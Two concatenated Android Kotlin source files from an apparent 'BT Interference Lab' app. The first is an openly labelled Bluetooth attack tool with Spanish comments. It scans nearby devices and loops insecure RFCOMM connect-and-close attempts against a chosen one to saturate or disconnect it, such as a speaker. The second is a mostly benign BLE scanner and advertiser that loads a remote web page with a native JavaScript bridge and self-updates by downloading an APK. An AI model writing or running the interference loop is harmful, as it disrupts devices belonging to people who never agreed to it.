package com.ghp2.btinterferencelab
import android.Manifest
import android.bluetooth.BluetoothAdapter
import android.bluetooth.BluetoothDevice
import android.bluetooth.BluetoothSocket
import android.content.BroadcastReceiver
import android.content.Context
import android.content.Intent
import android.content.IntentFilter
import android.content.pm.PackageManager
import android.os.Bundle
import android.os.Handler
import android.os.Looper
import android.util.Log
import android.view.View
import android.widget.*
import androidx.appcompat.app.AppCompatActivity
import androidx.core.app.ActivityCompat
import java.io.IOException
import java.util.UUID
import kotlin.concurrent.thread

class MainActivity : AppCompatActivity() {

    private lateinit var btnScan: Button
    private lateinit var tvStatus: TextView
    private lateinit var listView: ListView
    private lateinit var btnStartAttack: Button
    private lateinit var btnStopAttack: Button

    private val bluetoothAdapter: BluetoothAdapter? = BluetoothAdapter.getDefaultAdapter()
    
    // Lista de dispositivos encontrados (no vinculados necesariamente)
    private val discoveredDevices = mutableListOf<BluetoothDevice>()
    private lateinit var deviceAdapter: ArrayAdapter<String>

    private var isAttacking = false
    private var selectedDevice: BluetoothDevice? = null
    
    // UUID para Serial Port Profile (común en parlantes básicos)
    private val uuidSPP = UUID.fromString("00001101-0000-1000-8000-00805F9B34FB")

    override fun onCreate(savedInstanceState: Bundle?) {
        super.onCreate(savedInstanceState)
        setContentView(R.layout.activity_main)

        // Inicializar vistas
        btnScan = findViewById(R.id.btn_scan)
        tvStatus = findViewById(R.id.tv_status)
        listView = findViewById(R.id.device_list)
        btnStartAttack = findViewById(R.id.btn_start_attack)
        btnStopAttack = findViewById(R.id.btn_stop_attack)

        // Configurar adaptador de lista
        deviceAdapter = ArrayAdapter(this, android.R.layout.simple_list_item_1, emptyList())
        listView.adapter = deviceAdapter
        listView.choiceMode = ListView.CHOICE_MODE_SINGLE

        // Listener para selección
        listView.onItemClickListener = AdapterView.OnItemClickListener { _, view, position, _ ->
            val device = discoveredDevices[position]
            selectedDevice = device
            tvStatus.text = "Seleccionado: ${device.name ?: device.address}"
            btnStartAttack.isEnabled = true
            
            // Resaltar visualmente (opcional)
            val textView = view as TextView
            textView.setTextColor(resources.getColor(android.R.color.holo_blue_dark))
        }

        // Botón Escanear
        btnScan.setOnClickListener {
            if (!isScanning) {
                startDiscovery()
            } else {
                stopDiscovery()
            }
        }

        // Botón Atacar
        btnStartAttack.setOnClickListener {
            selectedDevice?.let { device ->
                startInterference(device)
            }
        }

        // Botón Detener
        btnStopAttack.setOnClickListener {
            stopInterference()
        }

        // Solicitar permisos si es necesario (Android 6+)
        checkPermissions()
    }

    private var isScanning = false
    private val discoveryReceiver = object : BroadcastReceiver() {
        override fun onReceive(context: Context?, intent: Intent?) {
            when (intent?.action) {
                BluetoothDevice.ACTION_FOUND -> {
                    val device = intent.getParcelableExtra<BluetoothDevice>(BluetoothDevice.EXTRA_DEVICE)
                    if (device != null) {
                        // Evitar duplicados
                        if (!discoveredDevices.contains(device)) {
                            discoveredDevices.add(device)
                            // Actualizar UI en el hilo principal
                            Handler(Looper.getMainLooper()).post {
                                val names = discoveredDevices.map { it.name ?: it.address }
                                deviceAdapter.addAll(names.sorted())
                                deviceAdapter.notifyDataSetChanged()
                            }
                        }
                    }
                }
                BluetoothAdapter.ACTION_DISCOVERY_FINISHED -> {
                    isScanning = false
                    btnScan.text = "Escanear Dispositivos"
                    tvStatus.text = "Escaneo finalizado. Selecciona uno."
                }
            }
        }
    }

    private fun startDiscovery() {
        if (bluetoothAdapter == null) {
            tvStatus.text = "Bluetooth no disponible"
            return
        }

        if (!bluetoothAdapter.isEnabled) {
            tvStatus.text = "Activa el Bluetooth"
            return
        }

        // Limpiar lista anterior
        discoveredDevices.clear()
        deviceAdapter.clear()
        
        isScanning = true
        btnScan.text = "Detener Escaneo"
        tvStatus.text = "Buscando dispositivos..."

        // Registrar receptor
        registerReceiver(discoveryReceiver, IntentFilter(BluetoothDevice.ACTION_FOUND))
        registerReceiver(discoveryReceiver, IntentFilter(BluetoothAdapter.ACTION_DISCOVERY_FINISHED))

        // Iniciar escaneo
        bluetoothAdapter.startDiscovery()
    }

    private fun stopDiscovery() {
        try {
            unregisterReceiver(discoveryReceiver)
        } catch (e: Exception) {
            // Ya estaba registrado o no existe
        }
        isScanning = false
        btnScan.text = "Escanear Dispositivos"
        tvStatus.text = "Escaneo detenido"
    }

    private fun startInterference(device: BluetoothDevice) {
        if (isAttacking) return
        
        isAttacking = true
        btnStartAttack.isEnabled = false
        btnStopAttack.visibility = View.VISIBLE
        btnStopAttack.isEnabled = true
        tvStatus.text = "Atacando a: ${device.name ?: device.address}..."

        thread {
            while (isAttacking) {
                var socket: BluetoothSocket? = null
                try {
                    // Usamos createInsecureRfcommSocketToServiceRecord para evitar requerir pairing
                    socket = device.createInsecureRfcommSocketToServiceRecord(uuidSPP)
                    
                    // Conectar puede tardar unos segundos
                    socket.connect()
                    
                    Log.d("Disruptor", "Conectado a ${device.name}")
                    
                    // Mantener conexión por un breve tiempo para saturar o desconectar
                    Thread.sleep(200) 
                    
                    socket.close()
                    Thread.sleep(100) // Pausa entre intentos
                    
                } catch (e: IOException) {
                    Log.e("Disruptor", "Error de conexión: ${e.message}")
                    try {
                        socket?.close()
                    } catch (ignored: IOException) {}
                    
                    // Si falla mucho, podrías añadir un delay mayor aquí
                    Thread.sleep(500) 
                } catch (e: InterruptedException) {
                    break
                }
            }
            
            // Volver al hilo principal cuando termine
            Handler(Looper.getMainLooper()).post {
                updateUIStopped()
            }
        }
    }

    private fun stopInterference() {
        isAttacking = false
        updateUIStopped()
    }

    private fun updateUIStopped() {
        btnStartAttack.isEnabled = true
        btnStopAttack.visibility = View.GONE
        btnStopAttack.isEnabled = false
        tvStatus.text = "Ataque detendido"
    }

    private fun checkPermissions() {
        // Permisos básicos para Bluetooth antiguo
        if (ActivityCompat.checkSelfPermission(this, Manifest.permission.BLUETOOTH) != PackageManager.PERMISSION_GRANTED ||
            ActivityCompat.checkSelfPermission(this, Manifest.permission.BLUETOOTH_ADMIN) != PackageManager.PERMISSION_GRANTED) {
            ActivityCompat.requestPermissions(this, arrayOf(Manifest.permission.BLUETOOTH, Manifest.permission.BLUETOOTH_ADMIN), 1)
        }
        
        // Para Android 12+ (API 31) necesitamos permisos específicos de descubrimiento y conexión
        if (android.os.Build.VERSION.SDK_INT >= android.os.Build.VERSION_CODES.S) {
            if (ActivityCompat.checkSelfPermission(this, Manifest.permission.BLUETOOTH_SCAN) != PackageManager.PERMISSION_GRANTED ||
                ActivityCompat.checkSelfPermission(this, Manifest.permission.BLUETOOTH_CONNECT) != PackageManager.PERMISSION_GRANTED) {
                ActivityCompat.requestPermissions(this, arrayOf(Manifest.permission.BLUETOOTH_SCAN, Manifest.permission.BLUETOOTH_CONNECT), 2)
            }
        }
    }

    override fun onDestroy() {
        super.onDestroy()
        // Asegurarse de detener el escaneo y el ataque al salir
        stopInterference()
        if (isScanning) {
            try {
                unregisterReceiver(discoveryReceiver)
            } catch (e: Exception) {}
        }
    }
}
import android.Manifest
import android.annotation.SuppressLint
import android.app.Activity
import android.content.Intent
import android.net.Uri
import android.provider.Settings
import androidx.core.content.FileProvider
import java.io.File
import java.net.HttpURLConnection
import java.net.URL
import android.bluetooth.BluetoothAdapter
import android.bluetooth.BluetoothDevice
import android.bluetooth.BluetoothSocket
import android.bluetooth.BluetoothManager
import android.bluetooth.le.BluetoothLeScanner
import android.bluetooth.le.BluetoothLeAdvertiser
import android.bluetooth.le.AdvertiseCallback
import android.bluetooth.le.AdvertiseData
import android.bluetooth.le.AdvertiseSettings
import android.os.ParcelUuid
import java.util.UUID
import android.bluetooth.le.ScanCallback
import android.bluetooth.le.ScanResult
import android.content.pm.PackageManager
import android.os.Build
import android.os.Bundle
import android.webkit.JavascriptInterface
import android.webkit.WebChromeClient
import android.webkit.WebView
import android.webkit.WebViewClient
import org.json.JSONObject

class MainActivity : Activity() {
    private lateinit var web: WebView
    private var scanner: BluetoothLeScanner? = null
    private var scanning = false

    private var advertiser: BluetoothLeAdvertiser? = null
    private var advertising = false
    @Volatile private var classicSocket: BluetoothSocket? = null
    @Volatile private var classicConnecting = false

    private val advertiseUuid =
        ParcelUuid(UUID.fromString("7a1e0001-6d5b-4f3a-9a7c-1e2d3c4b5a60"))

    private val permissionRequest = 41

    @Volatile private var pendingUpdateFile: File? = null
    @Volatile private var updateCheckInProgress = false

    // ---------- ESCANEO BLE -----------

    private val callback = object : ScanCallback() {
        override fun onScanResult(callbackType: Int, result: ScanResult) {
            val name = try { result.device.name } catch (_: SecurityException) { null }
            val payload = JSONObject().apply {
                put("id", result.device.address)
                put("name", name ?: result.scanRecord?.deviceName ?: "BLE sin nombre")
                put("rssi", result.rssi)
                put("timestamp", System.currentTimeMillis())
                put(
                    "connectable",
                    if (Build.VERSION.SDK_INT >= 26) result.isConnectable else JSONObject.NULL
                )
            }
            runOnUiThread {
                web.evaluateJavascript(
                    "window.onNativeBleResult && window.onNativeBleResult($payload)",
                    null
                )
            }
        }

        override fun onScanFailed(errorCode: Int) {
            runOnUiThread {
                web.evaluateJavascript(
                    "window.onNativeBleError && " +
                    "window.onNativeBleError('Error de escaneo BLE: $errorCode')",
                    null
                )
            }
        }
    }

    // ---------- ANUNCIOS DE PRUEBA BLE -----------

    private val advertiseCallback = object : AdvertiseCallback() {
        override fun onStartSuccess(settingsInEffect: AdvertiseSettings) {
            advertising = true
            runOnUiThread {
                web.evaluateJavascript(
                    "window.onNativeAdvertiseStarted && window.onNativeAdvertiseStarted()",
                    null
                )
            }
        }

        override fun onStartFailure(errorCode: Int) {
            advertising = false
            val msg = JSONObject.quote(
                "No se pudo iniciar el anuncio BLE (código $errorCode). " +
                "Verificá que Bluetooth esté activo y que ninguna otra app esté usando el anunciante."
            )
            runOnUiThread {
                web.evaluateJavascript(
                    "window.onNativeAdvertiseError && window.onNativeAdvertiseError($msg)",
                    null
                )
            }
        }
    }

    // ---------- CONEXION BLUETOOTH CLASICA RFCOMM/SPP -----------

    @SuppressLint("MissingPermission")
    private fun listPairedClassicDevices() {
        if (Build.VERSION.SDK_INT >= 31 && checkSelfPermission(Manifest.permission.BLUETOOTH_CONNECT) != PackageManager.PERMISSION_GRANTED) {
            requestBlePermissions(); notifyClassicStatus("Concedé el permiso Bluetooth y volvé a cargar la lista."); return
        }
        try {
            val adapter = (getSystemService(BLUETOOTH_SERVICE) as BluetoothManager).adapter
            if (adapter == null || !adapter.isEnabled) { notifyClassicDevices("[]"); notifyClassicStatus("Activá Bluetooth para ver dispositivos emparejados."); return }
            val array = org.json.JSONArray()
            adapter.bondedDevices.forEach { device -> array.put(JSONObject().apply { put("name", device.name ?: "Dispositivo sin nombre"); put("address", device.address) }) }
            notifyClassicDevices(array.toString())
            notifyClassicStatus(if (array.length() == 0) "No hay dispositivos emparejados. Emparejá uno desde Ajustes de Android." else "Elegí un dispositivo emparejado.")
        } catch (e: Exception) { notifyClassicStatus(e.message ?: "No se pudieron listar los dispositivos.") }
    }

    @SuppressLint("MissingPermission")
    private fun connectClassic(address: String) {
        if (Build.VERSION.SDK_INT >= 31 && checkSelfPermission(Manifest.permission.BLUETOOTH_CONNECT) != PackageManager.PERMISSION_GRANTED) { requestBlePermissions(); notifyClassicStatus("Falta el permiso para conectar por Bluetooth."); return }
        if (classicConnecting || classicSocket?.isConnected == true) { notifyClassicStatus("Ya hay una conexión activa o en curso. Desconectá primero."); return }
        classicConnecting = true; notifyClassicStatus("Conectando a " + address + "…")
        Thread {
            var candidate: BluetoothSocket? = null
            try {
                val adapter = (getSystemService(BLUETOOTH_SERVICE) as BluetoothManager).adapter ?: throw Exception("Bluetooth no está disponible.")
                if (!adapter.isEnabled) throw Exception("Activá Bluetooth.")
                adapter.cancelDiscovery()
                val device = adapter.getRemoteDevice(address)
                val spp = UUID.fromString("00001101-0000-1000-8000-00805F9B34FB")
                candidate = device.createRfcommSocketToServiceRecord(spp)
                candidate.connect(); classicSocket = candidate
                notifyClassicStatus("Conectado a " + (device.name ?: address) + " (" + address + ").")
                web.evaluateJavascript("window.onClassicConnected && window.onClassicConnected(" + JSONObject.quote(device.name ?: address) + "," + JSONObject.quote(address) + ")", null)
            } catch (e: Exception) {
                try { candidate?.close() } catch (_: Exception) {}
                notifyClassicStatus("No se pudo conectar: " + (e.message ?: "el equipo no acepta SPP/RFCOMM"))
                web.evaluateJavascript("window.onClassicDisconnected && window.onClassicDisconnected()", null)
            } finally { classicConnecting = false }
        }.start()
    }

    private fun disconnectClassic() {
        try { classicSocket?.close() } catch (_: Exception) {}
        classicSocket = null; notifyClassicStatus("Desconectado.")
        web.evaluateJavascript("window.onClassicDisconnected && window.onClassicDisconnected()", null)
    }

    private fun sendClassicText(value: String) {
        val socket = classicSocket
        if (socket == null || !socket.isConnected) { notifyClassicStatus("Primero conectá un dispositivo."); return }
        Thread { try { socket.outputStream.write(value.toByteArray(Charsets.UTF_8)); socket.outputStream.flush(); notifyClassicStatus("Datos enviados.") } catch (e: Exception) { notifyClassicStatus("Error al enviar: " + (e.message ?: "conexión cerrada")); disconnectClassic() } }.start()
    }

    private fun notifyClassicDevices(json: String) { web.evaluateJavascript("window.onClassicDevices && window.onClassicDevices(" + json + ")", null) }
    private fun notifyClassicStatus(message: String) { web.evaluateJavascript("window.onClassicStatus && window.onClassicStatus(" + JSONObject.quote(message) + ")", null) }
    // ---------- CICLO DE VIDA -----------

    @SuppressLint("SetJavaScriptEnabled")
    override fun onCreate(savedInstanceState: Bundle?) {
        super.onCreate(savedInstanceState)
        web = WebView(this)
        web.settings.javaScriptEnabled = true
        web.settings.domStorageEnabled = true
        web.webViewClient = WebViewClient()
        web.webChromeClient = WebChromeClient()
        web.addJavascriptInterface(NativeBleBridge(), "AndroidBle")
        setContentView(web)
        web.loadUrl("https://bt-interference-lab.onrender.com")
        requestBlePermissions()
    }

    override fun onResume() {
        super.onResume()
        val file = pendingUpdateFile
        if (file != null &&
            Build.VERSION.SDK_INT >= 26 &&
            packageManager.canRequestPackageInstalls()
        ) {
            installUpdate(file)
        }
    }

    override fun onDestroy() {
        stopBleScan()
        stopBleAdvertise()
        disconnectClassic()
        web.destroy()
        super.onDestroy()
    }

    // ---------- AUTO-UPDATE DESDE GITHUB -----------

    private fun checkForUpdate() {
        if (updateCheckInProgress) return
        updateCheckInProgress = true

        web.evaluateJavascript(
            "window.onUpdateStatus && window.onUpdateStatus('Buscando actualizaciones…')",
            null
        )

        Thread {
            var connection: HttpURLConnection? = null
            var download: HttpURLConnection? = null
            try {
                connection = URL(
                    "https://api.github.com/repos/ghp2/bt-interference-lab/releases/latest"
                ).openConnection() as HttpURLConnection
                connection.connectTimeout = 15000
                connection.readTimeout = 15000
                connection.setRequestProperty("Accept", "application/vnd.github+json")
                connection.setRequestProperty("User-Agent", "BT-Interference-Lab-Android")

                if (connection.responseCode !in 200..299) {
                    throw Exception("GitHub respondió HTTP ${connection.responseCode}.")
                }

                val release = JSONObject(
                    connection.inputStream.bufferedReader().use { it.readText() }
                )
                val latest = release.optString("tag_name").removePrefix("v")
                if (latest.isBlank()) throw Exception("GitHub no informó una versión válida.")

                val current =
                    packageManager.getPackageInfo(packageName, 0).versionName ?: "0"
                if (compareVersions(latest, current) <= 0) {
                    runOnUiThread {
                        web.evaluateJavascript(
                            "window.onUpdateStatus && " +
                            "window.onUpdateStatus('Ya tenés la última versión ($current).')",
                            null
                        )
                    }
                    return@Thread
                }

                val assets = release.optJSONArray("assets")
                    ?: throw Exception("La publicación no contiene APK.")
                var apkUrl: String? = null
                for (i in 0 until assets.length()) {
                    val asset = assets.getJSONObject(i)
                    if (asset.optString("name") == "app-release.apk") {
                        apkUrl = asset.optString("browser_download_url")
                    }
                }
                val url = apkUrl ?: throw Exception("No se encontró el archivo APK.")

                runOnUiThread {
                    web.evaluateJavascript(
                        "window.onUpdateStatus && " +
                        "window.onUpdateStatus('Nueva versión $latest. Descargando APK…')",
                        null
                    )
                }

                download = URL(url).openConnection() as HttpURLConnection
                download.connectTimeout = 20000
                download.readTimeout = 60000
                download.instanceFollowRedirects = true
                if (download.responseCode !in 200..299) {
                    throw Exception("No se pudo descargar el APK (HTTP ${download.responseCode}).")
                }

                val file = File(cacheDir, "bt-interference-lab-update.apk")
                download.inputStream.use { input ->
                    file.outputStream().use { output -> input.copyTo(output) }
                }
                if (file.length() < 100000) {
                    file.delete()
                    throw Exception("La descarga del APK parece incompleta.")
                }

                pendingUpdateFile = file
                runOnUiThread {
                    web.evaluateJavascript(
                        "window.onUpdateStatus && " +
                        "window.onUpdateStatus('Descarga completa. Preparando instalación…')",
                        null
                    )
                    if (Build.VERSION.SDK_INT >= 26 &&
                        !packageManager.canRequestPackageInstalls()
                    ) {
                        startActivity(
                            Intent(
                                Settings.ACTION_MANAGE_UNKNOWN_APP_SOURCES,
                                Uri.parse("package:$packageName")
                            )
                        )
                    } else {
                        installUpdate(file)
                    }
                }
            } catch (e: Exception) {
                val msg = JSONObject.quote(
                    e.message ?: "No se pudo comprobar la actualización."
                )
                runOnUiThread {
                    web.evaluateJavascript(
                        "window.onUpdateStatus && window.onUpdateStatus('Error: '+$msg)",
                        null
                    )
                }
            } finally {
                connection?.disconnect()
                download?.disconnect()
                updateCheckInProgress = false
            }
        }.start()
    }

    private fun compareVersions(a: String, b: String): Int {
        val av = a.split(".").map { it.toIntOrNull() ?: 0 }
        val bv = b.split(".").map { it.toIntOrNull() ?: 0 }
        for (i in 0 until maxOf(av.size, bv.size)) {
            val diff = av.getOrElse(i) { 0 }.compareTo(bv.getOrElse(i) { 0 })
            if (diff != 0) return diff
        }
        return 0
    }

    private fun installUpdate(file: File) {
        try {
            val uri = FileProvider.getUriForFile(
                this,
                "$packageName.fileprovider",
                file
            )
            val intent = Intent(Intent.ACTION_INSTALL_PACKAGE).apply {
                data = uri
                addFlags(Intent.FLAG_GRANT_READ_URI_PERMISSION)
            }
            startActivity(intent)
            pendingUpdateFile = null
        } catch (e: Exception) {
            val msg = JSONObject.quote(e.message ?: "No se pudo abrir el instalador.")
            web.evaluateJavascript(
                "window.onUpdateStatus && window.onUpdateStatus('Error: '+$msg)",
                null
            )
        }
    }

    // ---------- PERMISOS BLE -----------

    private fun requestBlePermissions() {
        val permissions = if (Build.VERSION.SDK_INT >= 31) {
            arrayOf(
                Manifest.permission.BLUETOOTH_SCAN,
                Manifest.permission.BLUETOOTH_CONNECT,
                Manifest.permission.BLUETOOTH_ADVERTISE
            )
        } else {
            arrayOf(Manifest.permission.ACCESS_FINE_LOCATION)
        }
        val missing = permissions.filter {
            checkSelfPermission(it) != PackageManager.PERMISSION_GRANTED
        }
        if (missing.isNotEmpty()) {
            requestPermissions(missing.toTypedArray(), permissionRequest)
        }
    }

    // ---------- ESCANEO BLE -----------

    @SuppressLint("MissingPermission")
    private fun startBleScan() {
        if (Build.VERSION.SDK_INT >= 31 &&
            (checkSelfPermission(Manifest.permission.BLUETOOTH_SCAN)
                != PackageManager.PERMISSION_GRANTED ||
             checkSelfPermission(Manifest.permission.BLUETOOTH_CONNECT)
                != PackageManager.PERMISSION_GRANTED)
        ) {
            requestBlePermissions()
            notifyError(
                "Faltan permisos Bluetooth. Concedelos y volvé a iniciar el escaneo."
            )
            return
        }

        val manager = getSystemService(BLUETOOTH_SERVICE) as BluetoothManager
        val adapter: BluetoothAdapter? = manager.adapter
        if (adapter == null || !adapter.isEnabled) {
            notifyError("Activá Bluetooth en Android para comenzar.")
            return
        }

        scanner = adapter.bluetoothLeScanner
        if (scanner == null) {
            notifyError("El escáner BLE no está disponible en este teléfono.")
            return
        }

        try {
            scanner?.startScan(callback)
            scanning = true
            web.evaluateJavascript(
                "window.onNativeBleStarted && window.onNativeBleStarted()",
                null
            )
        } catch (e: Exception) {
            notifyError(e.message ?: "No se pudo iniciar el escaneo.")
        }
    }

    @SuppressLint("MissingPermission")
    private fun stopBleScan() {
        try {
            if (scanning) scanner?.stopScan(callback)
        } catch (_: Exception) {}
        scanning = false
        web.evaluateJavascript(
            "window.onNativeBleStopped && window.onNativeBleStopped()",
            null
        )
    }

    // ---------- ANUNCIOS DE PRUEBA BLE -----------

    @SuppressLint("MissingPermission")
    private fun startBleAdvertise() {
        if (advertising) {
            notifyAdvertiseError("El anuncio BLE ya está iniciado.")
            return
        }

        if (Build.VERSION.SDK_INT >= 31 &&
            checkSelfPermission(Manifest.permission.BLUETOOTH_ADVERTISE)
                != PackageManager.PERMISSION_GRANTED
        ) {
            requestBlePermissions()
            notifyAdvertiseError(
                "Falta el permiso para anunciar BLE. Concedelo y volvé a intentar."
            )
            return
        }

        val manager = getSystemService(BLUETOOTH_SERVICE) as BluetoothManager
        val adapter = manager.adapter
        if (adapter == null || !adapter.isEnabled) {
            notifyAdvertiseError("Activá Bluetooth en Android.")
            return
        }

        if (!adapter.isMultipleAdvertisementSupported) {
            notifyAdvertiseError("Este teléfono no admite anuncios BLE.")
            return
        }

        advertiser = adapter.bluetoothLeAdvertiser
        if (advertiser == null) {
            notifyAdvertiseError("El anunciante BLE no está disponible.")
            return
        }

        // Anuncio BLE de prueba: configuración moderada, no destinada a interferir.
        val settings = AdvertiseSettings.Builder()
            .setAdvertiseMode(AdvertiseSettings.ADVERTISE_MODE_LOW_LATENCY)
            .setTxPowerLevel(AdvertiseSettings.ADVERTISE_TX_POWER_HIGH)
            .setConnectable(false)
            .setTimeout(0)
            .build()

        val data = AdvertiseData.Builder()
            .addServiceUuid(advertiseUuid)
            .setIncludeDeviceName(false)
            // .addServiceData(advertiseUuid, ByteArray(20) { it.toByte() }) // opcional
            .build()

        try {
            advertiser?.startAdvertising(settings, data, advertiseCallback)
        } catch (e: Exception) {
            advertising = false
            notifyAdvertiseError(e.message ?: "No se pudo iniciar la transmisión BLE.")
        }
    }

    @SuppressLint("MissingPermission")
    private fun stopBleAdvertise() {
        try {
            advertiser?.stopAdvertising(advertiseCallback)
        } catch (_: Exception) {}
        advertising = false
        web.evaluateJavascript(
            "window.onNativeAdvertiseStopped && window.onNativeAdvertiseStopped()",
            null
        )
    }

    // ---------- HELPERS JS -----------

    private fun notifyAdvertiseError(message: String) {
        val msg = JSONObject.quote(message)
        web.evaluateJavascript(
            "window.onNativeAdvertiseError && window.onNativeAdvertiseError($msg)",
            null
        )
    }

    private fun notifyError(message: String) {
        web.evaluateJavascript(
            "window.onNativeBleError && " +
            "window.onNativeBleError(${JSONObject.quote(message)})",
            null
        )
    }

    // ---------- BRIDGE JS -----------

    inner class NativeBleBridge {
        @JavascriptInterface fun startScan() { runOnUiThread { startBleScan() } }
        @JavascriptInterface fun stopScan() { runOnUiThread { stopBleScan() } }
        @JavascriptInterface fun startAdvertise() { runOnUiThread { startBleAdvertise() } }
        @JavascriptInterface fun stopAdvertise() { runOnUiThread { stopBleAdvertise() } }
        @JavascriptInterface fun checkForUpdate() { runOnUiThread { checkForUpdate() } }
        @JavascriptInterface fun listPairedDevices() { runOnUiThread { listPairedClassicDevices() } }
        @JavascriptInterface fun connectClassic(address: String) { runOnUiThread { connectClassic(address) } }
        @JavascriptInterface fun disconnectClassic() { runOnUiThread { disconnectClassic() } }
        @JavascriptInterface fun sendClassicText(value: String) { sendClassicText(value) }
    }
}
